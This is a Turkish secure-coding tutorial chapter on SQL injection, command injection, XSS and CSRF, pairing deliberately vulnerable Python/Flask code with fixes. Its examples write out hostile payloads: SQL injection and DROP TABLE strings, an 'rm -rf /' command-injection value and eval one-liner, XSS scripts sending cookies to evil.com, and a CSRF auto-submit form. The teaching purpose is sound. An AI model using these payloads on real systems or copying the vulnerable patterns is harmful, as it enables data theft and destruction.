---
title: 'Enjeksiyon Saldırıları ve Savunma'
description: 'SQL injection, command injection, XSS, CSRF saldırılarının Python kod örnekleriyle analizi ve parametreli sorgu, çıktı kodlama, CSRF token ile savunma yöntemleri.'
lastmod: 2026-12-23
hero: '/img/hero/virus-ve-kotu-amacli-yazilimlar.webp'
---

Bir sabah, sitenin kullanıcı tablosu yok. Loglarda tek bir garip satır var: `admin@app.com'; DROP TABLE users; --`. Biri giriş formuna bunu yazdı. Kod, yazılanı veritabanına olduğu gibi gönderdi. Veritabanı da söz dinleyip bütün kullanıcıları sildi.

**Özlü kural:** Dışarıdan gelen veri ile programın komutlarını asla aynı yerde birleştirme. Veri veri olarak, komut komut olarak kalmalı.

**Hızlı ipucu:** Kod tabanında `grep -ri "SELECT.*+\|INSERT.*+\|os.system\|eval(" .` çalıştır. Çıkan her satır, olası bir enjeksiyon noktasıdır.

OWASP (Açık Dünya Geneli Uygulama Güvenliği Projesi, İng. Open Worldwide Application Security Project) Top 10'un 2025 sürümünde enjeksiyon beşinci maddedir (A05:2025). Bu bölümde üç yaygın enjeksiyon türünü ve onlarla birlikte ele alınması gereken CSRF'yi Python kod örnekleriyle inceliyoruz (CSRF, 2025 listesinde A01 Broken Access Control altındadır): SQL enjeksiyonu (SQL injection), komut enjeksiyonu (command injection), XSS (siteler arası betik çalıştırma, İng. Cross-Site Scripting) ve CSRF (siteler arası istek sahteciliği, İng. Cross-Site Request Forgery).

## 58.1 SQL Injection

SQL injection, saldırganın veritabanına SQL kodu enjekte etmesidir. Web tarihindeki en yıkıcı açıklardan biridir. Hâlâ OWASP Top 10'dadır ve hâlâ binlerce sitede bulunur.

### Kötü Kod (Kırılgan)

```python
import sqlite3

def get_user(email):
    # DİKKAT: Bu kod güvensizdir!
    # Kullanıcı girişi doğrudan SQL içine string birleştirme ile yazılıyor
    query = "SELECT * FROM users WHERE email = '" + email + "'"
    conn = sqlite3.connect('app.db')
    cursor = conn.execute(query)
    return cursor.fetchone()
```

Saldırgan `email` parametresi olarak şunu gönderir:

```
admin@app.com' OR '1'='1
```

SQL sorgusu şu hale gelir:

```sql
SELECT * FROM users WHERE email = 'admin@app.com' OR '1'='1'
```

`'1'='1'` her zaman doğrudur. Bu sorgu tüm kullanıcılarla eşleşir. Buradaki kod yalnızca ilk satırı alır, o da çoğu zaman ilk açılan yönetici hesabıdır. Saldırgan `UNION` gibi eklemelerle başka tabloları da okuyabilir.

Daha kötüsü:

```
admin@app.com'; DROP TABLE users; --
```

Bu, users tablosunu siler (sürücü tek çağrıda birden fazla sorguya izin veriyorsa). Python'un `sqlite3` modülünde `execute()` tek sorgu çalıştırır, bu yüzden bu örnek orada hata verir. Buna güvenme: ilk saldırı yine de çalışır.

### Doğru Kod (Güvenli)

```python
import sqlite3

def get_user(email):
    # GÜVENLİ: Parameterized query kullanıyoruz
    # Soru işareti (?) bir yer tutucudur (placeholder)
    # Veritabanı, query ile parametreyi ayrı işler, enjekte edilemez
    query = "SELECT * FROM users WHERE email = ?"
    conn = sqlite3.connect('app.db')
    # İkinci parametre olarak email'i TUPLE olarak veriyoruz
    cursor = conn.execute(query, (email,))
    return cursor.fetchone()
```

Parameterized query'de SQL metni ile veri birbirinden ayrı tutulur. SQLite gibi motorlar SQL'i önce derler, değeri sonra bağlar. psycopg2 gibi bazı sürücüler ise değeri güvenli biçimde tırnaklayıp sorguya kendisi yerleştirir. Sonuç aynıdır: parametre asla SQL kodu olarak yorumlanmaz. `email` değişkeni ne içerirse içersin, sadece bir veri olarak kabul edilir.

{{< alert level="critical" >}}
Python'da string formatlama (f-string, .format(), %) SQL sorgularında ASLA kullanılmamalıdır. Hepsi injection açığı oluşturur. String birleştirme (+) de aynı şekilde yasaktır. Veritabanı sürücüsünün parameterized query API'sini (Uygulama Programlama Arayüzü, İng. Application Programming Interface) kullan.
{{< /alert >}}

**PostgreSQL örneği (psycopg2):**

```python
import psycopg2

def get_user(email, conn):
    # psycopg2'de önce cursor oluştur, sonra execute yap
    # Connection.execute() sqlite3'de var ama psycopg2'de yok
    cursor = conn.cursor()
    cursor.execute(
        "SELECT id, email, name FROM users WHERE email = %s",
        (email,)  # tuple olarak ver
    )
    return cursor.fetchone()
```

Buradaki `%s`, Python'un metin biçimlendirmesi değil, psycopg2'nin yer tutucusudur. Değeri ikinci parametre olarak ver, tırnaklamayı sürücü yapsın. `"..." % email` yazarsan kırılgan koda geri dönersin.

### Aynı Kural Node.js ve PHP'de

Dil değişir, kural değişmez: sorgu metni ayrı, değer ayrı gider.

```javascript
// Node.js (pg)
const { rows } = await pool.query(
  'SELECT id, email, name FROM users WHERE email = $1',
  [email]
);
```

```php
<?php
// PHP (PDO)
$stmt = $pdo->prepare('SELECT id, email, name FROM users WHERE email = ?');
$stmt->execute([$email]);
$user = $stmt->fetch();
```

Node.js'te gelen değerin türünü de kontrol et (`typeof email === 'string'`). JSON gövdesinde metin yerine nesne gönderilebilir ve bazı kütüphaneler bunu beklenmedik bir sorguya çevirir. Ekrana basarken PHP'de `htmlspecialchars($ad, ENT_QUOTES, 'UTF-8')`, EJS şablonunda `<%- %>` değil `<%= %>` kullan.

{{< accordion question="ORM beni SQL injection'dan korur mu?" id="orm-sql" >}}
Hayır, otomatik olarak değil. Django ORM, SQLAlchemy gibi ORM'ler parameterized query kullanır ve çoğu durumda korur. AMA raw SQL yazdığında (Django'da `raw()`, SQLAlchemy'de `text()`) yine string birleştirme yaparsan injection açığı oluşur. ORM iyi bir varsayılandır ama garanti değildir; raw SQL'de aynı kurallar geçerlidir.
{{< /accordion >}}

## 58.2 Command Injection

Command injection (komut enjeksiyonu), saldırganın uygulama üzerinden işletim sistemi komutu çalıştırmasıdır. Uygulama bir sistem komutu çağırıyorsa ve kullanıcı girdisi bu komuta dahil ediliyorsa, saldırgan kendi komutunu enjekte edebilir.

### Kötü Kod (Kırılgan)

```python
import os

def ping_host(host):
    # DİKKAT: Bu kod güvensizdir!
    # os.system kullanıcıdan gelen veriyi işletim sistemine gönderiyor
    # Saldırgan host parametresine komut enjekte edebilir
    os.system("ping -c 1 " + host)
```

Saldırgan `host` parametresi olarak şunu gönderir:

```
google.com; rm -rf /
```

İşletim sistemi şu komutu çalıştırır:

```bash
ping -c 1 google.com; rm -rf /
```

`;` kabukta (shell) "yeni komut başla" demektir. İkinci komut (`rm -rf /`) bütün dosyaları silmeye çalışır. Bazı sistemler komutu tam bu haliyle reddeder, ama saldırganın elinde sayısız başka komut vardır: gizli anahtarlarını okur, arka kapı bırakır, sıradaki sunucuya geçer.

### Doğru Kod (Güvenli)

```python
import subprocess

def ping_host(host):
    # GÜVENLİ: subprocess.run kullan + shell=False
    # Argümanları liste olarak ver, string olarak değil
    # shell=False sayesinde metin komut olarak yorumlanmaz
    # validate_host aşağıda: tire ile başlayan girdiyi de reddeder
    subprocess.run(
        ["ping", "-c", "1", validate_host(host)],
        shell=False,
        capture_output=True,
        text=True,
        timeout=5
    )
```

`shell=False` ile her argüman ayrı bir liste elemanı olarak işletim sistemine iletilir. `host` değişkeni ne içerirse içersin, tek bir argüman olarak kabul edilir, ayrı bir komut olarak çalışmaz. Ama bu tek başına yetmez: `-f` gibi tireyle başlayan bir değer, `ping` için bir seçenektir (argüman enjeksiyonu). Bu yüzden girdiyi de doğrula.

{{< alert level="warning" >}}
`os.system()` fonksiyonunu dışarıdan gelen veriyle güvenli kullanmak neredeyse imkânsızdır. Modern Python kodunda gördüğünde bunu bir uyarı işareti say. Yerine her zaman `subprocess.run(shell=False)` kullan.
{{< /alert >}}

**Ekstra savunma: input validation.** Host parametresinin gerçekten bir domain adı olduğunu doğrula:

```python
import re

def validate_host(host):
    # Harf veya rakamla başlar; sonra harf, rakam, nokta ve tire gelebilir
    # ; | & $ ( ) gibi karakterler ve "-f" gibi seçenekler reddedilir
    # fullmatch kullan: re.match + $ sondaki satır sonunu kabul eder
    if not re.fullmatch(r'[a-zA-Z0-9][a-zA-Z0-9.-]{0,252}', host):
        raise ValueError("Geçersiz host adresi")
    return host

def ping_host(host):
    safe_host = validate_host(host)
    subprocess.run(
        ["ping", "-c", "1", safe_host],
        capture_output=True, timeout=5
    )
```

## 58.3 XSS (Cross-Site Scripting)

XSS, saldırganın web sayfasına JavaScript kodu enjekte etmesidir. Kullanıcının tarayıcısı o kodu sayfanın parçası sanır ve çalıştırır. Çerezler (cookie) çalınabilir, oturum ele geçirilebilir, tuş vuruşları kaydedilebilir.

Üç türü vardır:

**Reflected XSS:** Kullanıcının URL'den gönderdiği veri, sayfaya yansıtılır. `https://site.com/search?q=<script>...</script>`

**Stored XSS:** Saldırganın girdiği veri veritabanına kaydedilir ve her ziyaretçiye gösterilir. Yorum alanına JavaScript yazmak gibi. En tehlikeli türdür çünkü herkesi etkiler.

**DOM-based XSS:** Sunucu değil, tarayıcıdaki JavaScript kodu kullanıcının verisini DOM'a (sayfanın tarayıcıdaki yapısı, İng. Document Object Model) yazar.

### Kötü Kod (Kırılgan)

```python
# Flask örneği - KÖTÜ
from flask import Flask, request

app = Flask(__name__)

@app.route('/search')
def search():
    # DİKKAT: Kullanıcı girişi doğrudan HTML içine yazılıyor
    # Hiçbir encode/escape yapılmıyor
    q = request.args.get('q', '')
    return f'<h1>Arama sonuçları: {q}</h1>'
```

Saldırgan URL'ye şunu yazar:

```
/search?q=<script>document.location='https://evil.com/steal?c='%2Bdocument.cookie</script>
```

`%2B`, artı işaretinin URL'deki yazılışıdır; düz `+` yazılsa sunucu onu boşluk sayar. Cookie'de `HttpOnly` bayrağı yoksa kullanıcının cookie'si saldırganın sitesine gönderilir.

### Doğru Kod (Güvenli)

**Çözüm 1: Otomatik escaping (Template engine)**

Modern template engine'ler (Jinja2, Django Templates) varsayılan olarak HTML escaping uygular:

```python
# Flask + Jinja2 - GÜVENLİ (otomatik escape)
from flask import Flask, request, render_template_string

app = Flask(__name__)

@app.route('/search')
def search():
    q = request.args.get('q', '')
    # Jinja2 {{ q }} ifadesi otomatik olarak HTML encode eder
    # < becomes &lt;, > becomes &gt; vb.
    return render_template_string('<h1>Arama sonuçları: {{ q }}</h1>', q=q)
```

**Çözüm 2: Manuel escaping**

```python
import html

def render_search(q):
    # html.escape() tehlikeli karakterleri HTML entity'lerine çevirir
    # <  becomes  &lt;
    # >  becomes  &gt;
    # "  becomes  &quot;
    # &  becomes  &amp;
    safe_q = html.escape(q)
    return f'<h1>Arama sonuçları: {safe_q}</h1>'
```

**JavaScript tarafında:**

```javascript
// KÖTÜ: innerHTML kullanıcı verisini raw olarak yazar
element.innerHTML = userInput  // XSS açığı!

// DOĞRU: textContent kullanıcı verisini metin olarak yazar
element.textContent = userInput  // Güvenli

// DOĞRU: DOMPurify ile sanitize et (HTML izin veriyorsan)
element.innerHTML = DOMPurify.sanitize(userInput)
```

{{< dodont >}}
+ Parameterized query kullan
+ subprocess.run(shell=False) kullan
+ Template engine'in otomatik escaping'ini açık tut
+ Input validation whitelist ile yap
- innerHTML ile kullanıcının verisini yazma
- os.system() veya shell=True kullanma
- f-string ile SQL sorgusu oluşturma
- eval() veya exec() ile kullanıcı verisi çalıştırma
{{< /dodont >}}

## 58.4 CSRF (Cross-Site Request Forgery)

CSRF, saldırganın kullanıcının haberi olmadan, kullanıcının oturumunu kullanarak sitede işlem yapmasıdır. Kullanıcı siteye giriş yapmıştır, aynı tarayıcıda saldırganın sitesini ziyaret eder. Saldırganın sitesi, kullanıcının tarayıcısından siteye istek gönderir. Tarayıcı oturum çerezini de eklerse site, isteğin kullanıcıdan geldiğini sanar.

**Örnek senaryo:** Kullanıcı bankada giriş yapmıştır. Başka bir sekmede kötü niyetli bir siteye girer. O sitenin içinde gizli bir form vardır:

```html
<!-- Saldırganın sitesindeki gizli form -->
<!-- Kullanıcı görmez, ama tarayıcı bu formu bankaya gönderir -->
<form action="https://bank.com/transfer" method="POST" id="evil-form">
    <input type="hidden" name="to" value="saldirgan_hesap">
    <input type="hidden" name="amount" value="100000">
</form>
<script>document.getElementById('evil-form').submit()</script>
```

Cookie'ye bir kısıt konmamışsa tarayıcı onu otomatik ekler. Banka "kullanıcı kendi istedi" der ve parayı transfer eder.

### Savunma: CSRF Token

```python
# Flask örneği - CSRF koruması
from flask import Flask, session, request, render_template
import os
import hmac
import secrets

app = Flask(__name__)
# Kodda DEĞİL, environment variable'da
app.secret_key = os.environ['FLASK_SECRET_KEY']

@app.route('/transfer', methods=['GET'])
def transfer_form():
    # Token'ı oturum başına bir kez üret, forma göm
    if 'csrf_token' not in session:
        session['csrf_token'] = secrets.token_urlsafe(32)
    return render_template('transfer.html', csrf_token=session['csrf_token'])

@app.route('/transfer', methods=['POST'])
def transfer():
    # 1. CSRF token kontrol et (sabit süreli
    #    karşılaştırma - timing attack önlemi)
    token = session.get('csrf_token')
    form_token = request.form.get('csrf_token', '')

    # Oturumda token yoksa REDDET: iki boş değerin karşılaştırması True döner
    if not token or not hmac.compare_digest(
            token.encode(), form_token.encode()):
        return "CSRF token geçersiz", 403
    
    # 2. İşlemi gerçekleştir
    do_transfer(request.form['to'], request.form['amount'])
    return "Transfer başarılı"
```

Forma CSRF token eklenir:

```html
<form action="/transfer" method="POST">
    <!-- Her oturum için benzersiz, rastgele token -->
    <!-- Saldırgan bu token'ı bilemez -->
    <input type="hidden" name="csrf_token" value="{{ csrf_token }}">
    <input name="to" placeholder="Alıcı hesap">
    <input name="amount" placeholder="Tutar">
    <button type="submit">Gönder</button>
</form>
```

**Ek savunma: SameSite cookie:**

```python
# Cookie'yi SameSite=Lax ile set et
# Başka siteden gelen POST ve gömülü isteklerde cookie gitmez.
# Linke tıklayarak açılan GET isteklerinde gider: GET ile veri değiştirme
response.set_cookie(
    'session',
    session_id,
    httponly=True,     # JavaScript erişemesin
    secure=True,       # Sadece HTTPS
    samesite='Lax'     # Başka siteden gelen POST'ta cookie gönderme
)
```

{{< alert level="tip" >}}
Django, CSRF korumasını yeni projelerde açık getirir. Flask'ta Flask-WTF kur ve `CSRFProtect(app)` ile tüm uygulamada aç. Çerçevenin kendi CSRF korumasını kullan, kendi çözümünü yazma. En önemlisi, onu kapatma.
{{< /alert >}}

## 58.5 Input Validation ve Output Encoding

Tüm enjeksiyon türlerinin kök nedeni (root cause) aynıdır: program, veriyi komuttan ayıramaz. Bu sorunu iki katmanda çözersin:

### Input Validation (Giriş Doğrulama)

Dışarıdan gelen her veriyi, beklenen formata uyması için doğrula. "Kullanıcı adı sadece harf ve rakam içerebilir" gibi bir kural koy ve uymayan veriyi reddet.

```python
import re
from datetime import datetime

def validate_email(email):
    """Email formatını doğrula"""
    pattern = r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}'
    if not re.fullmatch(pattern, email):
        raise ValueError("Geçersiz email formatı")
    return email

def validate_age(age_str):
    """Yaş değerini doğrula"""
    try:
        age = int(age_str)
    except ValueError:
        raise ValueError("Yaş bir sayı olmalı")
    
    if age < 0 or age > 150:
        raise ValueError("Yaş 0-150 arasında olmalı")
    return age

def validate_date(date_str):
    """Tarih formatını doğrula (YYYY-MM-DD)"""
    try:
        return datetime.strptime(date_str, '%Y-%m-%d')
    except ValueError:
        raise ValueError("Tarih YYYY-MM-DD formatında olmalı")
```

**Kural: Beyaz liste (whitelist) yaklaşımı.** Hangi karakterlerin izinli olduğunu tanımla, diğerlerini reddet. "Hangi karakterleri yasaklayayım?" yaklaşımı (kara liste, blacklist) her zaman delik bırakır. Çünkü saldırgan, senin aklına gelmeyen bir karakter bulur.

Ama insan adlarında dikkatli ol. Şule, Nuñez ve O'Brien gerçek adlardır; yalnızca A-Z'ye izin veren kural gerçek kullanıcıyı dışarıda bırakır. Serbest metinde uzunluğu sınırla, korumayı parametreli sorguya ve çıktı kodlamaya bırak.

### Output Encoding (Çıkış Kodlaması)

Veriyi nereye yazacağına göre farklı encode et. HTML'e yazarken HTML encode, SQL'e yazarken parameterized query, komut satırına yazarken argüman listesi:

```python
import html
import json

# HTML'e yazarken: HTML entity encode
def render_in_html(user_input):
    return html.escape(user_input)

# <script> içine gömerken: JSON encode + < > & kaçışı
def render_in_js(user_input):
    # json.dumps tek başına YETMEZ: "</script>" metnini olduğu gibi bırakır
    # Jinja2 kullanıyorsan bunun yerine {{ deger|tojson }} yaz
    return (json.dumps(user_input)
            .replace('<', '\\u003c')
            .replace('>', '\\u003e')
            .replace('&', '\\u0026'))

# URL'e yazarken: URL encode
from urllib.parse import quote
def render_in_url(user_input):
    return quote(user_input, safe='')
```

{{< alert level="info" >}}
Hangi encode'un kullanılacağı, verinin nereye gideceğine bağlıdır. HTML sayfasına giden veri HTML encode, sayfadaki `<script>` içine giden veri JSON encode ve `<`, `>`, `&` kaçışı (Jinja2'de `|tojson`), URL parametresine giden veri URL encode edilir. Yanlış encode, yanlış koruma demektir.
{{< /alert >}}

{{< accordion question="eval() ve exec() neden tehlikeli?" id="eval-danger" >}}
Python'da `eval()` ve `exec()` fonksiyonları string'i Python kodu olarak çalıştırır. Eğer bu string'in içinde kullanıcıdan gelen veri varsa, saldırgan Python kodu enjekte eder. `eval("__import__('os').system('rm -rf /')")` tek satırda sisteminde komut çalıştırır. Altın kural: kullanıcı verisini ASLA eval() veya exec() fonksiyonuna verme. Hiçbir input validation bunu güvenli hale getiremez.
{{< /accordion >}}

{{< accordion question="ORM kullanırken SQL injection nereden sızabilir?" id="orm-again" >}}
Üç yerden: 1) `raw()`, `text()` veya Django'nun `extra()` metoduyla, metin birleştirerek yazılan ham SQL. 2) Değer yerine ad: tablo adı, sütun adı ve sıralama yönü parametre olarak gönderilemez. Sıralanacak sütunu kullanıcı seçiyorsa, seçimi sabit bir izinli listeyle karşılaştır. 3) Kullanıcının belirlediği sözlüğü sorgu metoduna açmak: `filter(**request_data)`. Django, Kasım 2025'te tam bu türden bir SQL injection açığını kapattı (CVE-2025-64459). Kural: ORM kullan, ham SQL'den kaçın, filtre alanlarını kendin seç, framework'ü güncel tut.
{{< /accordion >}}

{{< scenario label="Senaryo: Stored XSS ile Oturum Çalma" >}}
Bir e-ticaret sitesinde ürün yorumları var. Kullanıcılar yorum yazabiliyor. Saldırgan, yorum alanına şunu yazıyor: `<script>fetch('https://evil.com/steal?cookie='+document.cookie)</script>`. Site yorumu kaydediyor ve diğer kullanıcılara encode etmeden gösteriyor. Her yorumu gören kullanıcının tarayıcısı bu JavaScript'i çalıştırıyor. Session cookie'de `HttpOnly` bayrağı da olmadığı için cookie saldırganın sunucusuna gidiyor. Saldırgan bu cookie ile kullanıcının hesabına giriş yapıyor. Çözüm: template engine'in otomatik escaping'i açık olmalıydı ya da yorum ekrana basılırken `html.escape()` uygulanmalıydı. Stored XSS tek bir enjeksiyonla binlerce kullanıcıyı vurabilir.
{{< /scenario >}}

{{< checklist title="Enjeksiyon Savunma Kontrol Listesi" >}}
- SQL sorgularında string birleştirme yok, parametreli sorgu (parameterized query) var
- os.system() yok, subprocess.run(shell=False) ve girdi doğrulama var
- Template engine otomatik escaping açık
- JavaScript tarafında kullanıcı verisi innerHTML ile değil textContent ile yazılıyor
- Veri değiştiren her formda CSRF token var
- GET istekleri hiçbir veriyi değiştirmiyor
- Cookie'lerde SameSite=Lax veya Strict var
- eval() ve exec() kullanılmıyor
- Girdi doğrulama (input validation) beyaz liste yaklaşımıyla yapılıyor
- Çıktı kodlama (output encoding) hedef bağlama göre doğru yapılıyor
{{< /checklist >}}

**Gerçek olay:** Ekim 2015'te saldırganlar, İngiliz telekom şirketi TalkTalk'ın yıllar önce satın aldığı bir işletmeden kalan eski web sayfalarına SQL injection ile sızdı. 156.959 müşterinin kişisel verisine ulaştılar, bunların 15.656'sında banka hesap bilgisi de vardı. İngiltere veri koruma kurumu ICO 400.000 sterlin ceza kesti ve bu saldırının önleminin yıllardır bilindiğini vurguladı. Ders: unutulan sayfa da saldırı yüzeyidir (attack surface). İnternette neyin açık olduğunu bil, hepsini test et.

**Benzetme:** Enjeksiyon, bir garsona sipariş verirken "ayrıca kasaya gidip bana 1000 TL ver" cümlesini siparişin içine gizlemektir. Garson iki talimatı tek bir sipariş sanar ve ikisini de uygular. Parametreli sorgu ise garsona üzerinde "yemek adı" kutusu olan bir form vermektir. O kutuya ne yazarsan yaz, yemek adıdır; asla talimat sayılmaz.

## İlgili Bölümler

- [Güvenli Kodlama Temelleri](/tr/guvenli-kodlama-temelleri/)
- [Kimlik Doğrulama ve Oturum Yönetimi](/tr/kimlik-dogrulama-ve-yetkilendirme/)
- [Erişim Kontrolü ve API Güvenliği](/tr/erisim-kontrolu-ve-api-guvenligi/)
- [Tehdit Modelleme Çerçeveleri](/tr/tehdit-modelleme-cerceveleri/)
- [Dosya Yükleme ve Dış Veri](/tr/dosya-yukleme-ve-dis-veri/)
